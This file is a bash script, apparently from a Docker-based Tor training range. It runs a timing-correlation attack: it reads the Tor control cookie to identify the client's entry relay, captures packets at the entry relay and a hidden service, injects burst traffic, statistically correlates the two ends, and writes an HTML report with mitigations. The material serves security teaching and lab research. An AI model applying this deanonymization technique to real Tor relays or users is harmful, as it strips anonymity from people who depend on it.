#!/bin/bash
#===============================================================================
# lib/attack/timing.sh - 时序分析攻击
#===============================================================================


# 获取第一跳指纹
get_first_hop_fingerprint() {
    local client="$1"
    local cookie_hex=$(docker exec "$client" xxd -ps /var/lib/tor/control_auth_cookie 2>/dev/null | tr -d '\n')
    if [[ -z "$cookie_hex" ]]; then
        return 1
    fi
    local output=$(docker exec "$client" sh -c "
        {
            printf 'AUTHENTICATE %s\r\n' '$cookie_hex'
            printf 'GETINFO circuit-status\r\n'
            printf 'QUIT\r\n'
        } | socat - TCP:127.0.0.1:9051,shut-down 2>/dev/null
    ")
    local fingerprint=$(echo "$output" | grep -oE '\$[0-9A-F]{40}~[^, ]*' | head -1 | sed 's/^\$//; s/~.*//')
    echo "$fingerprint"
}

get_relay_name_by_fingerprint() {
    local fingerprint="$1"
    local containers=$(docker ps --format '{{.Names}}' | grep -E '^tor-(dirauth|relay|exitrelay|hsdir)')
    for name in $containers; do
        local fp=$(docker exec "$name" cat /var/lib/tor/fingerprint 2>/dev/null | awk '{print $2}')
        if [[ "$fp" == "$fingerprint" ]]; then
            echo "$name"
            return 0
        fi
    done
    return 1
}

# 普通模式
analyze_timing_normal() {
    local timestamps_entry="$1"
    local timestamps_exit="$2"
    local analysis_file="$3"
    python3 <<EOF > "${analysis_file}"
import sys
import math
def read_timestamps(filename):
    ts = []
    with open(filename) as f:
        for line in f:
            line=line.strip()
            if line:
                try:
                    ts.append(float(line))
                except: pass
    return ts
def intervals(t):
    return [t[i+1]-t[i] for i in range(len(t)-1)]
def pearson(x,y):
    n=len(x)
    if n==0: return 0.0
    sx=sum(x); sy=sum(y); sxy=sum(x[i]*y[i] for i in range(n))
    sx2=sum(xi*xi for xi in x); sy2=sum(yi*yi for yi in y)
    num=n*sxy - sx*sy
    den=math.sqrt((n*sx2 - sx*sx)*(n*sy2 - sy*sy))
    return num/den if den!=0 else 0.0
entry_ts = read_timestamps("${timestamps_entry}")
exit_ts = read_timestamps("${timestamps_exit}")
if not entry_ts or not exit_ts:
    print("错误: 未捕获到足够的数据包"); sys.exit(1)
start = max(entry_ts[0], exit_ts[0])
end = min(entry_ts[-1], exit_ts[-1])
entry_ts = [t for t in entry_ts if start<=t<=end]
exit_ts = [t for t in exit_ts if start<=t<=end]
entry_int = intervals(entry_ts)
exit_int = intervals(exit_ts)
min_len = min(len(entry_int), len(exit_int))
if min_len>0:
    corr = pearson(entry_int[:min_len], exit_int[:min_len])
else:
    corr = 0.0
print("=== 时序相关性分析（普通模式 - 基于时间间隔）===")
print(f"入口数据包数: {len(entry_ts)}")
print(f"出口数据包数: {len(exit_ts)}")
print(f"有效时间间隔对数: {min_len}")
print(f"皮尔逊相关系数: {corr:.4f}")
if corr > 0.5:
    print("结果: 强相关性 -> 存在时序关联，匿名性可能被破坏")
elif corr > 0.2:
    print("结果: 中等相关性 -> 存在部分关联")
else:
    print("结果: 弱相关性 -> 无明显时序特征")
EOF
}

# 突发模式
analyze_timing_burst() {
    local timestamps_entry="$1"
    local timestamps_exit="$2"
    local analysis_file="$3"
    python3 <<EOF > "${analysis_file}"
import sys, math, numpy as np
from scipy.signal import correlate
def read_timestamps(filename):
    ts=[]
    with open(filename) as f:
        for line in f:
            line=line.strip()
            if line:
                try:
                    ts.append(float(line))
                except: pass
    return ts
entry_ts = read_timestamps("${timestamps_entry}")
exit_ts = read_timestamps("${timestamps_exit}")
if not entry_ts or not exit_ts:
    print("错误: 未捕获到足够的数据包"); sys.exit(1)
# 重叠时间过滤
start = max(entry_ts[0], exit_ts[0])
end = min(entry_ts[-1], exit_ts[-1])
entry_ts = [t for t in entry_ts if start<=t<=end]
exit_ts = [t for t in exit_ts if start<=t<=end]
if len(entry_ts)==0 or len(exit_ts)==0:
    print("错误: 过滤后无重叠数据"); sys.exit(1)
# 突发窗口过滤 (0.01秒窗口)
t_min = min(entry_ts[0], exit_ts[0])
t_max = max(entry_ts[-1], exit_ts[-1])
bin_width = 0.01
bins = np.arange(t_min, t_max + bin_width, bin_width)
entry_hist, _ = np.histogram(entry_ts, bins=bins)
exit_hist, _ = np.histogram(exit_ts, bins=bins)
common = [i for i in range(len(entry_hist)) if entry_hist[i]>0 and exit_hist[i]>0]
if common:
    first, last = common[0], common[-1]
    new_start = bins[first]
    new_end = bins[last+1]
    entry_ts = [t for t in entry_ts if new_start<=t<=new_end]
    exit_ts = [t for t in exit_ts if new_start<=t<=new_end]
    print(f"过滤后时间范围: {new_start:.3f} - {new_end:.3f} 秒", file=sys.stderr)
# 重新计算直方图用于互相关
t_min = min(entry_ts[0], exit_ts[0])
t_max = max(entry_ts[-1], exit_ts[-1])
bins = np.arange(t_min, t_max + bin_width, bin_width)
entry_hist, _ = np.histogram(entry_ts, bins=bins)
exit_hist, _ = np.histogram(exit_ts, bins=bins)
# 归一化互相关
corr = correlate(entry_hist, exit_hist, mode='same')
# 归一化因子
norm = np.sqrt(np.sum(entry_hist**2) * np.sum(exit_hist**2))
if norm != 0:
    corr_norm = corr / norm
else:
    corr_norm = corr
best_idx = np.argmax(corr_norm)
max_corr_norm = corr_norm[best_idx]
# 突发检测
burst_threshold = 5
entry_burst = [i for i,v in enumerate(entry_hist) if v>=burst_threshold]
exit_burst = [i for i,v in enumerate(exit_hist) if v>=burst_threshold]
entry_burst_times = [t_min + i*bin_width for i in entry_burst]
exit_burst_times = [t_min + i*bin_width for i in exit_burst]

used_exit = [False] * len(exit_burst_times)
matches = 0
for et in entry_burst_times:
    for i, xt in enumerate(exit_burst_times):
        if not used_exit[i] and abs(et - xt) < 0.2:
            matches += 1
            used_exit[i] = True
            break
print("=== 时序相关性分析（突发模式 - 互相关+突发匹配）===")
print(f"入口数据包数: {len(entry_ts)}")
print(f"出口数据包数: {len(exit_ts)}")
print(f"归一化互相关峰值: {max_corr_norm:.4f}")
print(f"入口突发窗口数: {len(entry_burst_times)}")
print(f"出口突发窗口数: {len(exit_burst_times)}")
print(f"匹配的突发数: {matches}")
if max_corr_norm > 0.5:
    print("结果: 强突发关联 -> 存在明显的时序匹配")
elif max_corr_norm > 0.2:
    print("结果: 中等突发关联 -> 存在部分匹配")
else:
    print("结果: 弱关联 -> 未检测到明显突发模式")
EOF
}

attack_timing() {
    local target_entry="${1:-}"
    local target_exit="${2:-${ATTACK_TARGET2:-tor-hs1}}"
    local duration="${3:-${ATTACK_DURATION:-60}}"
    local mode="${TIMING_MODE:-burst}"
    local timestamp=$(date +%Y%m%d_%H%M%S)
    
    if [[ -z "$target_entry" ]]; then
        echo "[*] 未指定入口中继，正在自动获取客户端使用的第一个中继..."
        local client="tor-client1"
        local fingerprint=$(get_first_hop_fingerprint "$client")
        if [[ -n "$fingerprint" ]]; then
            target_entry=$(get_relay_name_by_fingerprint "$fingerprint")
            if [[ -n "$target_entry" ]]; then
                echo "[+] 自动检测到入口中继: $target_entry (指纹: $fingerprint)"
            else
                echo "[-] 未找到对应中继容器，将尝试使用第一个中继"
                first_relay=$(docker ps --format '{{.Names}}' | grep '^tor-relay' | sort -V | head -1)
                [[ -z "$first_relay" ]] && first_relay="tor-exitrelay"
                target_entry="$first_relay"
            fi
        else
            echo "[-] 无法获取客户端第一个中继，使用第一个中继"
            first_relay=$(docker ps --format '{{.Names}}' | grep '^tor-relay' | sort -V | head -1)
            [[ -z "$first_relay" ]] && first_relay="tor-exitrelay"
            target_entry="$first_relay"
        fi
    fi
    
    local pcap_entry="${EVIDENCE_DIR}/timing/pcap/entry/timing_entry_${timestamp}.pcap"
    local pcap_exit="${EVIDENCE_DIR}/timing/pcap/exit/timing_exit_${timestamp}.pcap"
    local timestamps_entry="${EVIDENCE_DIR}/timing/logs/timestamps/entry/timestamps_entry_${timestamp}.txt"
    local timestamps_exit="${EVIDENCE_DIR}/timing/logs/timestamps/exit/timestamps_exit_${timestamp}.txt"
    local analysis_file="${EVIDENCE_DIR}/timing/logs/analysis/timing_analysis_${timestamp}.txt"
    
    echo "[攻击场景] 时序分析攻击 (${mode}模式) | 入口: ${target_entry} | 出口: ${target_exit} | 时长: ${duration}s"
    
    if ! docker ps --format '{{.Names}}' | grep -q "^${target_entry}$"; then
        echo "✗ 错误: 容器 ${target_entry} 未运行"; exit 1
    fi
    if ! docker ps --format '{{.Names}}' | grep -q "^${target_exit}$"; then
        echo "✗ 错误: 容器 ${target_exit} 未运行"; exit 1
    fi
    
    echo "[1/4] 清理环境..."
    timeout 5 docker exec --user root ${target_entry} sh -c "pkill -9 tcpdump 2>/dev/null; rm -f /tmp/entry.pcap" 2>/dev/null || true
    timeout 5 docker exec --user root ${target_exit} sh -c "pkill -9 tcpdump 2>/dev/null; rm -f /tmp/exit.pcap" 2>/dev/null || true
    sleep 1
    
    echo "[2/4] 启动双端抓包..."
    docker exec --user root ${target_entry} sh -c "
        rm -f /tmp/entry.pcap
        nohup timeout $((duration + 10)) tcpdump -i any -w /tmp/entry.pcap -s 0 -tttt >/dev/null 2>&1 &
    " &
    docker exec --user root ${target_exit} sh -c "
        rm -f /tmp/exit.pcap
        nohup timeout $((duration + 10)) tcpdump -i any -w /tmp/exit.pcap -s 0 -tttt >/dev/null 2>&1 &
    " &
    sleep 3
    
    echo "[3/4] 生成流量..."
    if [[ "$mode" == "burst" ]]; then
        generate_timing_traffic_burst "${duration}" "${target_exit}"
    else
        generate_timing_traffic_normal "${duration}" "${target_exit}"
    fi
    
    echo "[4/4] 等待抓包完成（${duration}秒）..."
    sleep $((duration + 5))
    
    docker cp ${target_entry}:/tmp/entry.pcap "${pcap_entry}" 2>/dev/null || echo "✗ 入口 PCAP 提取失败"
    docker cp ${target_exit}:/tmp/exit.pcap "${pcap_exit}" 2>/dev/null || echo "✗ 出口 PCAP 提取失败"
    
    docker exec --user root ${target_entry} sh -c "tcpdump -tt -r /tmp/entry.pcap 2>/dev/null | awk '{print \$1}'" > "${timestamps_entry}"
    docker exec --user root ${target_exit} sh -c "tcpdump -tt -r /tmp/exit.pcap 2>/dev/null | awk '{print \$1}'" > "${timestamps_exit}"
    
    echo "    分析时序相关性 (${mode}模式)..."
    if [[ "$mode" == "burst" ]]; then
        analyze_timing_burst "${timestamps_entry}" "${timestamps_exit}" "${analysis_file}"
    else
        analyze_timing_normal "${timestamps_entry}" "${timestamps_exit}" "${analysis_file}"
    fi
    echo "    ✓ 分析报告已保存: ${analysis_file}"
    
    generate_timing_report "${target_entry}" "${target_exit}" "${duration}" "${timestamp}" "${pcap_entry}" "${pcap_exit}" "${analysis_file}" "${mode}"
}

generate_timing_traffic_normal() {
    local duration="$1"
    local target_exit="$2"
    local client="tor-client1"
    local hs_num=$(echo "$target_exit" | grep -oE 'tor-hs[0-9]+' | grep -oE '[0-9]+' | head -1)
    [[ -z "$hs_num" ]] && hs_num=1
    local onion=$(docker exec tor-hs${hs_num} cat /var/lib/tor/hidden_service/hostname 2>/dev/null | tr -d '\r')
    if [[ -z "$onion" ]]; then
        echo "    ! 无法获取隐藏服务 .onion 地址，跳过流量生成"
        return
    fi
    local client_ip=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' ${client} 2>/dev/null)
    [[ -z "$client_ip" ]] && { echo "    ! 无法获取客户端 IP"; return; }
    echo "    - 生成从 ${client} 到 ${onion} 的普通访问序列 (单个请求，随机间隔1~3秒)"
    docker exec -d ${client} sh -c "
        sleep 5
        for i in \$(seq 1 $((duration / 5 + 1))); do
            curl -s --connect-timeout 8 --socks5-hostname ${client_ip}:9050 http://${onion}/ >/dev/null
            sleep \$(( RANDOM % 3 + 1 ))
        done
    " >/dev/null 2>&1
}

generate_timing_traffic_burst() {
    local duration="$1"
    local target_exit="$2"
    local client="tor-client1"
    local hs_num=$(echo "$target_exit" | grep -oE 'tor-hs[0-9]+' | grep -oE '[0-9]+' | head -1)
    [[ -z "$hs_num" ]] && hs_num=1
    local onion=$(docker exec tor-hs${hs_num} cat /var/lib/tor/hidden_service/hostname 2>/dev/null | tr -d '\r')
    if [[ -z "$onion" ]]; then
        echo "    ! 无法获取隐藏服务 .onion 地址，跳过流量生成"
        return
    fi
    local client_ip=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' ${client} 2>/dev/null)
    [[ -z "$client_ip" ]] && { echo "    ! 无法获取客户端 IP"; return; }
    echo "    - 生成从 ${client} 到 ${onion} 的突发访问序列 (5个并发请求后静默5秒)"
    docker exec -d ${client} sh -c "
        sleep 5
        end_time=\$(( \$(date +%s) + ${duration} ))
        while [ \$(date +%s) -lt \$end_time ]; do
            for i in 1 2 3 4 5; do
                curl -s --connect-timeout 2 --socks5-hostname ${client_ip}:9050 http://${onion}/ >/dev/null &
            done
            wait
            sleep 5
        done
    " >/dev/null 2>&1
}

generate_timing_report() {
    local target_entry="$1"
    local target_exit="$2"
    local duration="$3"
    local timestamp="$4"
    local pcap_entry="$5"
    local pcap_exit="$6"
    local analysis_file="$7"
    local mode="$8"
    local report_file="${EVIDENCE_DIR}/timing/reports/timing_report_${mode}_${timestamp}.html"
    
    local entry_pkts=$(grep "入口数据包数:" "${analysis_file}" 2>/dev/null | awk '{print $2}')
    local exit_pkts=$(grep "出口数据包数:" "${analysis_file}" 2>/dev/null | awk '{print $2}')
    local core_val="N/A"
    local extra_stats=""
    if [[ "$mode" == "burst" ]]; then
        core_val=$(grep "归一化互相关峰值" "${analysis_file}" 2>/dev/null | awk '{print $NF}')
        local entry_burst=$(grep "入口突发窗口数:" "${analysis_file}" 2>/dev/null | awk '{print $2}')
        local exit_burst=$(grep "出口突发窗口数:" "${analysis_file}" 2>/dev/null | awk '{print $2}')
        local matches=$(grep "匹配的突发数:" "${analysis_file}" 2>/dev/null | awk '{print $2}')
        extra_stats="
            <div class=\"info-card\"><label>入口突发窗口数</label><value>${entry_burst:-N/A}</value></div>
            <div class=\"info-card\"><label>出口突发窗口数</label><value>${exit_burst:-N/A}</value></div>
            <div class=\"info-card\"><label>匹配的突发数</label><value>${matches:-N/A}</value></div>
        "
    else
        core_val=$(grep "皮尔逊相关系数" "${analysis_file}" 2>/dev/null | awk '{print $NF}')
    fi
    
    local result_text=""
    local result_class="badge-warning"
    if [[ "$mode" == "burst" ]]; then
        if (( $(echo "$core_val > 0.5" | bc -l 2>/dev/null) )); then
            result_text="强突发关联 - 攻击成功"
            result_class="badge-danger"
        elif (( $(echo "$core_val > 0.2" | bc -l 2>/dev/null) )); then
            result_text="中等突发关联 - 存在部分关联"
            result_class="badge-warning"
        else
            result_text="弱关联 - 无明显时序特征"
            result_class="badge-success"
        fi
    else
        if (( $(echo "$core_val > 0.5" | bc -l 2>/dev/null) )); then
            result_text="强相关性 - 匿名性可能被破坏"
            result_class="badge-danger"
        elif (( $(echo "$core_val > 0.2" | bc -l 2>/dev/null) )); then
            result_text="中等相关性 - 存在部分关联"
            result_class="badge-warning"
        else
            result_text="弱相关性 - Tor有效模糊时序特征"
            result_class="badge-success"
        fi
    fi

    local alert_text=""
    local core_label=""
    local core_explain=""
    local extra_paragraph=""
    if [[ "$mode" == "burst" ]]; then
        alert_text="通过注入突发流量模式，攻击者能够关联入口与出口的流量，揭示通信关系。"
        core_label="归一化互相关峰值"
        core_explain="该值越接近1，表示入口和出口的流量突发模式越一致。超过0.5通常认为存在强关联。"
        extra_paragraph='<p><strong>突发匹配数</strong>：表示入口突发窗口中有多少个能在出口找到时间相近的对应突发。高匹配率（&gt;80%）证明两端流量模式高度同步。</p>'
    else
        alert_text="在普通模式下，Tor自身的随机延迟有效模糊了时序特征，使得简单的相关性分析难以关联通信双方。"
        core_label="皮尔逊相关系数"
        core_explain="该值越接近1，表示入口和出口的数据包间隔序列线性相关越强。低于0.2说明Tor成功模糊了时序特征。"
        extra_paragraph=""
    fi

    cat > "${report_file}" << EOF
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>Tor网络时序分析攻击报告 (${mode}模式) - ${timestamp}</title>
    <style>
        body { font-family: "Segoe UI", "Microsoft YaHei", Arial, sans-serif; line-height: 1.6; margin: 0; padding: 0; background: #f0f2f5; color: #333; }
        .container { max-width: 1000px; margin: 20px auto; background: white; box-shadow: 0 2px 8px rgba(0,0,0,0.1); border-radius: 8px; overflow: hidden; }
        .header { background: linear-gradient(135deg, #d32f2f 0%, #b71c1c 100%); color: white; padding: 30px; text-align: center; }
        .header h1 { margin: 0; font-size: 28px; font-weight: 600; }
        .section { padding: 25px 30px; border-bottom: 1px solid #e8e8e8; }
        .section-title { font-size: 20px; color: #d32f2f; font-weight: 600; margin-bottom: 15px; padding-left: 10px; border-left: 4px solid #d32f2f; }
        .info-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin: 20px 0; }
        .info-card { background: #fafafa; padding: 15px; border-radius: 6px; border-left: 3px solid #1976d2; }
        .info-card label { display: block; color: #666; font-size: 12px; margin-bottom: 5px; }
        .info-card value { display: block; font-size: 18px; font-weight: 600; color: #333; }
        .evidence-box { background: #ffebee; border: 1px solid #ef9a9a; border-radius: 6px; padding: 15px; margin: 15px 0; }
        .code { background: #263238; color: #aed581; font-family: "Courier New", monospace; padding: 15px; border-radius: 4px; font-size: 13px; line-height: 1.5; max-height: 400px; overflow-y: auto; white-space: pre-wrap; word-wrap: break-word; }
        .defense-list { background: #e8f5e9; border-left: 4px solid #4caf50; padding: 15px 20px; margin: 15px 0; }
        .defense-list li { margin: 8px 0; }
        .command { background: #f5f5f5; border: 1px solid #ddd; border-radius: 4px; padding: 10px 15px; font-family: "Courier New", monospace; font-size: 13px; margin: 10px 0; }
        .footer { background: #fafafa; padding: 20px 30px; text-align: center; color: #999; font-size: 12px; border-top: 1px solid #e8e8e8; }
        .badge { display: inline-block; padding: 4px 12px; border-radius: 12px; font-size: 12px; font-weight: 600; margin-right: 8px; }
        .badge-danger { background: #ffebee; color: #c62828; }
        .badge-warning { background: #fff9c4; color: #f57c00; }
        .badge-success { background: #c8e6c9; color: #2e7d32; }
        table { width: 100%; border-collapse: collapse; margin: 15px 0; }
        th, td { padding: 12px; text-align: left; border-bottom: 1px solid #e0e0e0; }
        th { background: #fafafa; font-weight: 600; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>📊 Tor网络时序分析攻击报告 (${mode}模式)</h1>
            <div style="margin-top: 10px; opacity: 0.9; font-size: 14px;">
                基于Docker的匿名网络攻防演练平台 | 生成时间: $(date '+%Y年%m月%d日 %H:%M:%S')
            </div>
        </div>
        <div class="section">
            <div class="section-title">📋 执行摘要</div>
            <div class="info-grid">
                <div class="info-card"><label>监控点1 (入口)</label><value>${target_entry}</value></div>
                <div class="info-card"><label>监控点2 (出口)</label><value>${target_exit}</value></div>
                <div class="info-card"><label>采样时长</label><value>${duration} 秒</value></div>
                <div class="info-card"><label>分析模式</label><value>${mode}</value></div>
                <div class="info-card"><label>入口数据包数</label><value>${entry_pkts:-N/A}</value></div>
                <div class="info-card"><label>出口数据包数</label><value>${exit_pkts:-N/A}</value></div>
                ${extra_stats}
                <div class="info-card"><label>攻击结果</label><value><span class="badge ${result_class}">${result_text}</span></value></div>
            </div>
            <div class="evidence-box">
                <div style="color: #c62828; font-weight: 600; margin-bottom: 10px;">⚠️ 安全警示</div>
                <p>本次演练成功演示了<strong>时序分析攻击</strong>对Tor匿名通信的威胁。${alert_text}</p>
            </div>
        </div>
        <div class="section">
            <div class="section-title">🔍 技术细节分析</div>
            <h4 style="margin-top: 20px; color: #555;">1. 攻击原理</h4>
            <p>时序分析攻击通过监控客户端入口中继和隐藏服务侧节点的数据包到达时间，利用统计方法判断两者是否存在关联。Tor网络虽然加密数据，但无法完全隐藏时间模式。</p>
            <h4 style="margin-top: 20px; color: #555;">2. 分析结果详情</h4>
            <div class="code">
                $(cat "${analysis_file}" 2>/dev/null | sed 's/&/\&amp;/g; s/</\&lt;/g; s/>/\&gt;/g; s/$/<br>/')
            </div>
            <h4 style="margin-top: 20px; color: #555;">3. 核心指标解读</h4>
            <p><strong>${core_label}</strong> = ${core_val}<br>${core_explain}</p>
            ${extra_paragraph}
        </div>
        <div class="section">
            <div class="section-title">🛡️ 防御与缓解方案</div>
            <div class="defense-list">
                <ol>
                    <li><strong>流量填充（Padding）</strong>：在Tor配置中启用<code>PaddingStatistics 1</code>和<code>CircuitPadding</code>，注入虚假流量打乱时序模式。</li>
                    <li><strong>随机延迟</strong>：在客户端或服务端人为引入随机延迟，破坏时间关联性。</li>
                    <li><strong>恒定速率发送</strong>：以固定速率发送数据，消除突发特征。</li>
                    <li><strong>多路复用</strong>：将多个请求混合在同一电路中，增加分析难度。</li>
                    <li><strong>使用VPN前置</strong>：在Tor之前增加一层VPN，进一步混淆入口流量。</li>
                </ol>
            </div>
        </div>
        <div class="section">
            <div class="section-title">📁 原始证据索引</div>
            <div class="command">
入口PCAP文件: ${pcap_entry}<br>
出口PCAP文件: ${pcap_exit}<br>
分析日志: ${analysis_file}<br><br>
查看入口抓包: docker exec ${target_entry} tcpdump -nn -r /tmp/entry.pcap<br>
查看出口抓包: docker exec ${target_exit} tcpdump -nn -r /tmp/exit.pcap
            </div>
            <p style="margin-top: 15px; color: #666; font-size: 13px;">
                <strong>注：</strong>PCAP文件采用Linux SLL2格式，需使用容器内tcpdump 4.99+版本读取。
            </p>
        </div>
        <div class="footer">
            <p><strong>Tor-Lab 网络靶场平台</strong> | 基于Docker的匿名网络攻防演练系统</p>
            <p style="margin-top: 8px; font-size: 11px; color: #aaa;">
                本报告仅供网络安全教学研究使用 | 实验环境：私有隔离网络
            </p>
        </div>
    </div>
</body>
</html>
EOF

    echo ""
    echo "=========================================="
    echo "✓ 时序分析攻击完成 (${mode}模式)"
    echo "HTML报告: file://${PWD}/${report_file}"
    echo "=========================================="
}
